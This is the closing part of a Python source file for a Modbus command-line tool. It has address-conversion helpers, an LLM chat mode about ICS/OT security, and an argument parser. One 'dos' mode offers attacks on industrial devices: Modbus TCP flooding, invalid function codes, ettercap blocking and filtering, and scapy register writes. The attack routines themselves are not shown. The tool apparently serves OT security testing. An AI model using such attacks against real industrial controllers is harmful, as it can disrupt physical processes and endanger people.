    byte_address = starting_byte + byte_offset
    return f"%IX{byte_address}.{bit_position}"

def get_input_register_address(register_number, starting_address=100):
    """
    Returns the %IW address of an input register based on the register number (0-based).

    Parameters:
    - register_number (int): The 0-based index of the register (e.g., 0 for first register).
    - starting_address (int): The starting register address (default is 100).

    Returns:
    - str: Address in %IW<Register> format
    """
    if register_number < 0:
        raise ValueError("Input register number must be 0 or greater.")
    reg_address = starting_address + register_number
    return f"%IW{reg_address}"

def chat_mode(args=None):
    import sys
    print("Welcome to Modbus LLM Chat! Type 'exit' to quit.\n")
    print("This is an expert assistant for the Modbus All-in-One Tool.\nYou can ask about Modbus, ICS/OT security, attacks, or how to use this tool's features and modes.\n")
    system_message = (
        "You are an ICS/OT security expert specializing in Modbus protocol. Answer questions about Modbus, industrial security, and Modbus attacks. Keep responses concise and technical."
    )
    ai_debug = False
    use_gpt2 = False
    use_ollama = False
    if args is not None:
        ai_debug = getattr(args, 'ai_debug', False)
        use_gpt2 = getattr(args, 'use_gpt2', False)
        use_ollama = getattr(args, 'use_ollama', False)
    history = []
    while True:
        user_input = input("You: ")
        if user_input.strip().lower() == "exit":
            break
        # Build prompt with system message and history
        prompt = system_message
        for turn in history[-10:]:
            prompt += f"User: {turn['user']}\nAI: {turn['ai']}\n"
        prompt += f"User: {user_input}\nAI:"
        ai_reply = ""
        if use_gpt2:
            if ai_debug:
                print("[DEBUG] Sending prompt to GPT-2:\n" + prompt)
            try:
                from transformers import pipeline
                generator = pipeline("text-generation", model="gpt2")
                result = generator(prompt, max_length=200, num_return_sequences=1)
                if ai_debug:
                    print(f"[DEBUG] GPT-2 raw response: {result}")
                ai_reply = result[0]['generated_text'][len(prompt):].strip()
            except Exception as e:
                ai_reply = f"[!] Could not get response from GPT-2: {e}"
        else:
            if ai_debug:
                print("[DEBUG] Sending prompt to LLM:\n" + prompt)
            try:
                import requests
                response = requests.post(
                    "http://localhost:11434/api/generate",
                    json={"model": "mistral-nemo:12b", "prompt": prompt, "stream": False},
                    timeout=60
                )
                if ai_debug:
                    print(f"[DEBUG] LLM raw response: {response.text}")
                ai_reply = response.json().get("response", "").strip()
            except Exception as e:
                ai_reply = f"[!] Error communicating with LLM: {e}"
        print(f"AI: {ai_reply}\n")
        history.append({"user": user_input, "ai": ai_reply})

def main():
    parser = argparse.ArgumentParser(
        description="""Modbus Tool\n\n""" + modbus_type_info,
        formatter_class=argparse.RawTextHelpFormatter
    )
    subparsers = parser.add_subparsers(dest="mode", help="Mode: read, write, check, dos, or chat")

    # Read subcommand
    read_parser = subparsers.add_parser("read", help="Read values from one or more Modbus devices")
    read_parser.add_argument("--ips", required=True, help="Comma-separated list of IP[:port], e.g. 1.1.1.1:502,1.1.1.2. If port omitted, defaults to 502.")
    read_parser.add_argument("-t", "--type", required=True, help="Memory type: coils[QX], discrete_inputs[IX], holding_registers[QW], input_registers[IW]")
    read_parser.add_argument("-r", "--range", help="Range to read, e.g. 100-110 or 101.0-101.7")
    read_parser.add_argument("-a", "--address", help="Single address to read")
    read_parser.add_argument("-A", "--addresses", help="Comma-separated list of addresses to read, e.g. 100,105,110 or 101.0,102.3")
    read_parser.add_argument("-b", "--bit-address-style", choices=["index", "decimal"], default="decimal", help="Style (default: decimal)")
    read_parser.add_argument("-n", "--interval", type=int, default=1, help="Interval between reads (in seconds)")
    read_parser.add_argument("-m", "--monitor", action="store_true", help="Highlight in red when a value changes (monitor mode)")
    read_parser.add_argument('--ai-debug', action='store_true', help='Enable debug output for LLM (Ollama) queries')
    read_parser.add_argument('--use-gpt2', action='store_true', help='Use Hugging Face GPT-2 model for LLM suggestions')
    read_parser.add_argument('--use-ollama', action='store_true', help='Use Ollama for LLM suggestions (default)')

    # Write subcommand
    write_parser = subparsers.add_parser("write", help="Write value to one or more Modbus devices")
    write_parser.add_argument("--ips", required=True, help="Comma-separated list of IP[:port], e.g. 1.1.1.1:502,1.1.1.2. If port omitted, defaults to 502.")
    write_parser.add_argument("-t", "--type", required=True, help="Memory type: coils[QX], holding_registers[QW]")
    write_parser.add_argument("-a", "--address", help="Address to write to. Format: address:value, e.g. 100:1")
    write_parser.add_argument("-A", "--addresses", help="Comma-separated address:value pairs, e.g. 100:1,105:0,110:1 or 101.0:1,102.3:0")
    write_parser.add_argument("-b", "--bit-address-style", choices=["index", "decimal"], default="decimal", help="Style")
    write_parser.add_argument("-l", "--loop", action="store_true", help="Continuously write in a loop. Default is 1 second interval.")
    write_parser.add_argument("-n", "--interval", type=int, default=1, help="Interval between writes (in seconds)")
    write_parser.add_argument('--ai-debug', action='store_true', help='Enable debug output for LLM (Ollama) queries')
    write_parser.add_argument('--use-gpt2', action='store_true', help='Use Hugging Face GPT-2 model for LLM suggestions')
    write_parser.add_argument('--use-ollama', action='store_true', help='Use Ollama for LLM suggestions (default)')

    # Check subcommand
    check_parser = subparsers.add_parser("check", help="Check connectivity to one or more Modbus devices")
    check_parser.add_argument("--ips", required=True, help="Comma-separated list of IP[:port], e.g. 1.1.1.1:502,1.1.1.2. If port omitted, defaults to 502.")
    check_parser.add_argument('--ai-debug', action='store_true', help='Enable debug output for LLM (Ollama) queries')
    check_parser.add_argument('--use-gpt2', action='store_true', help='Use Hugging Face GPT-2 model for LLM suggestions')
    check_parser.add_argument('--use-ollama', action='store_true', help='Use Ollama for LLM suggestions (default)')

    # DoS subcommand
    dos_parser = subparsers.add_parser("dos", help="Denial of Service attacks (flooding, invalid function code, ettercap block, or scapy-based attacks)")
    dos_parser.add_argument("--ips", required=False, help="Comma-separated list of IP[:port], e.g. 1.1.1.1:502,1.1.1.2. If port omitted, defaults to 502. Required for all attacks.")
    # (for ettercap-block, --ettercap-block is still used)
    dos_parser.add_argument("--attack-type", required=True, choices=["modbus-tcp-flood", "invalid-func-code", "ettercap-block", "ettercap-filter", "scapy-write-register"], help="Attack type")
    dos_parser.add_argument("--type", choices=["coils", "discrete_inputs", "holding_registers", "input_registers", "qx", "ix", "qw", "iw"], help="Memory type (same as read/write, required for flood/invalid-func-code)")
    dos_parser.add_argument("--duration", type=int, default=10, help="Attack duration in seconds (default: 10)")
    dos_parser.add_argument("--rate", type=int, default=50, help="Requests per second (default: 50, only for flood/invalid-func-code)")
    dos_parser.add_argument("--address", type=str, default="0", help="Address to use (supports bit-style, e.g. 101.2, or integer, only for flood/invalid-func-code)")
    dos_parser.add_argument("--count", type=int, default=1, help="Count/quantity to use (default: 1, only for flood/invalid-func-code)")
    dos_parser.add_argument("--invalid-codes", type=str, default="0x99,0xff", help="Comma-separated invalid function codes in hex (default: 0x99,0xff, only for invalid-func-code)")
    # --ettercap-block is deprecated; use --ips for ettercap-block mode
    dos_parser.add_argument("--interface", "-I", type=str, help="Network interface to use for Ettercap (e.g., eth0, enp0s3)")
    dos_parser.add_argument("--filter-file", type=str, help="Path to a custom Ettercap filter (.filter/.ecf). Used only with --attack-type ettercap-filter")
    # Scapy attack specific arguments
    dos_parser.add_argument("--register-address", type=int, help="Register address to write to (for scapy-write-register)")
    dos_parser.add_argument("--register-value", type=int, help="Value to write to register (for scapy-write-register)")
    dos_parser.add_argument("--unit-id", type=int, default=1, help="Modbus unit ID (default: 1, for scapy-write-register)")

    # Chat subcommand
    chat_parser = subparsers.add_parser("chat", help="Interactive chat with LLM and Modbus tool. Use /read, /write, /check, or ask questions.")
    chat_parser.add_argument('--ai-debug', action='store_true', help='Enable debug output for LLM (Ollama/GPT-2) queries')
    chat_parser.add_argument('--use-gpt2', action='store_true', help='Use Hugging Face GPT-2 model for LLM suggestions')
    chat_parser.add_argument('--use-ollama', action='store_true', help='Use Ollama for LLM suggestions (default)')

    # Convert-coil subcommand
    convert_parser = subparsers.add_parser("convert", help="Convert address/number to protocol-specific address format")
    convert_parser.add_argument("--type", type=str, required=True, help="Type of address: coils/qx, holding_registers/qw, discrete_inputs/ix, input_registers/iw")
    convert_parser.add_argument("--number", type=int, required=True, help="Number (0-based index, e.g., coil number 0, register number 0)")
    convert_parser.add_argument("--start-address", type=int, default=100, help="Starting address (default: 100)")
    convert_parser.description = """
Convert mode: Convert logical numbers to Modbus protocol-specific address formats.

Supported types:
  coils/qx              → %QX<Byte>.<Bit> format (e.g., %QX100.0)
  holding_registers/qw  → %QW<Register> format (e.g., %QW100)
  discrete_inputs/ix    → %IX<Byte>.<Bit> format (e.g., %IX100.0)
  input_registers/iw    → %IW<Register> format (e.g., %IW100)

Examples:
  --type coils --number 0 --start-address 100     → %QX100.0
  --type qw --number 5 --start-address 100        → %QW105
  --type discrete_inputs --number 8 --start-address 100  → %IX101.0
  --type iw --number 10 --start-address 200       → %IW210

Note: Numbers are 0-based (0 = first coil/register, 1 = second, etc.)
"""

    # Show help if no arguments are provided
    if len(sys.argv) == 1:
        parser.print_help(sys.stderr)
        sys.exit(0)

    args = parser.parse_args()

    # Show subparser help if required arguments are missing
    if args.mode is None:
        parser.print_help(sys.stderr)
        sys.exit(0)
    if args.mode == "read":
        if not (hasattr(args, 'ips') and args.ips):
            read_parser.print_help(sys.stderr)
            sys.exit(0)
        run_read_mode(args)
    elif args.mode == "write":
        if not (hasattr(args, 'ips') and args.ips):
            write_parser.print_help(sys.stderr)
            sys.exit(0)
        run_write_mode(args)
    elif args.mode == "check":
        if not (hasattr(args, 'ips') and args.ips):
            check_parser.print_help(sys.stderr)
            sys.exit(0)
        run_check_mode(args)
    elif args.mode == "dos":
        # Validate required args for each attack type
        if args.attack_type == "ettercap-block":
            if not args.ips:
                print("[!] --ips is required for --attack-type ettercap-block")
                dos_parser.print_help(sys.stderr)
                sys.exit(0)
        elif args.attack_type == "ettercap-filter":
            if not getattr(args, 'filter_file', None):
                print("[!] --filter-file is required for --attack-type ettercap-filter")
                dos_parser.print_help(sys.stderr)
                sys.exit(0)
        elif args.attack_type == "scapy-write-register":
            if not (getattr(args, 'register_address', None) and getattr(args, 'register_value', None)):
                print("[!] --register-address and --register-value are required for --attack-type scapy-write-register")
                dos_parser.print_help(sys.stderr)
                sys.exit(0)
        else:
            # For other attack types, require ip, port, type
            if not (args.ips and args.type):
                print("[!] --ips and --type are required for this attack type")
                dos_parser.print_help(sys.stderr)
                sys.exit(0)
        run_dos_mode(args)
    elif args.mode == "chat":
        chat_mode(args)
        return

    elif args.mode == "convert":
        t = args.type.lower()
        if t in ["coils", "qx"]:
            try:
                address = get_coil_address(args.number, args.start_address)
                print(f"Coil #{args.number} → Address: {address}")
            except ValueError as e:
                print(f"Error: {e}")
        elif t in ["holding_registers", "qw"]:
            try:
                address = get_holding_register_address(args.number, args.start_address)
                print(f"Holding Register #{args.number} → Address: {address}")
            except ValueError as e:
                print(f"Error: {e}")
        elif t in ["discrete_inputs", "ix"]:
            try:
                address = get_discrete_input_address(args.number, args.start_address)
                print(f"Discrete Input #{args.number} → Address: {address}")
            except ValueError as e:
                print(f"Error: {e}")
        elif t in ["input_registers", "iw"]:
            try:
                address = get_input_register_address(args.number, args.start_address)
                print(f"Input Register #{args.number} → Address: {address}")
            except ValueError as e:
                print(f"Error: {e}")
        else:
            print(f"Error: Unsupported type '{args.type}'. Only 'coils/qx', 'holding_registers/qw', 'discrete_inputs/ix', and 'input_registers/iw' are supported right now.")
        return

if __name__ == "__main__":
    main()
